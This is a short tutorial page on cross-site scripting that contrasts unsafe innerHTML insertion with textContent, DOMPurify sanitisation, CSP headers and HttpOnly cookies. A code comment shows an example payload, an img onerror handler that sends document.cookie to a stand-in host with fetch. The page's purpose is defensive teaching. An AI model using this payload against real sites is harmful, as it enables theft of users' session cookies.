---
title: 'Cross-site scripting'
summary: 'Cross-site scripting (XSS) lets an attacker run their code in other users'' browsers through your page. Escape output and add a CSP.'
resources:
  - type: docs
    title: 'XSS prevention'
    url: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
  - type: docs
    title: 'Content Security Policy (MDN)'
    url: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
---

## Untrusted text, trusted page

```javascript
// XSS: attacker text runs as code in other users' browsers

// BAD: inserting user text as HTML
element.innerHTML = comment;
// comment = '<img src=x onerror="fetch(\'https://evil.test/?c=\' + document.cookie)">'
// -> the browser runs the attacker's code on your site

// GOOD: insert as text
element.textContent = comment;

// React / Vue / Angular escape by default. Danger zones:
//   dangerouslySetInnerHTML, v-html, [innerHTML], href="javascript:..."

// If you MUST show HTML (a rich-text editor), sanitize it first
import DOMPurify from 'dompurify';
element.innerHTML = DOMPurify.sanitize(userHtml);

// Extra layer: a Content-Security-Policy header
// Content-Security-Policy: default-src 'self'; script-src 'self'
```

```figure
type: flow
caption: "Stored XSS."
items:
  - label: "Attacker posts a comment"
    note: "Contains code."
    icon: user
  - label: "Saved in the database"
    note: "No cleaning."
    icon: database
  - label: "Victim opens the page"
    note: "Comment is inserted as HTML."
    icon: browser
  - label: "Code runs as the victim"
    note: "Steals data or acts for them."
    icon: warning
```

```figure
type: layers
caption: "Defenses."
items:
  - label: "Escape output"
    note: "textContent, framework defaults."
    icon: check
  - label: "Sanitize HTML"
    note: "DOMPurify when needed."
    icon: gear
  - label: "CSP header"
    note: "Limits what scripts run."
    icon: lock
  - label: "HttpOnly cookies"
    note: "Code cannot read them."
    icon: lock
```

## Common mistakes

- Using `innerHTML` or `v-html` with user data.
- Allowing `javascript:` links from user input.
- Believing input filters are enough. Escape on output, in the right context.

## Try it yourself

Create a page that shows a comment with `innerHTML`, try a harmless test payload, then switch to `textContent`.
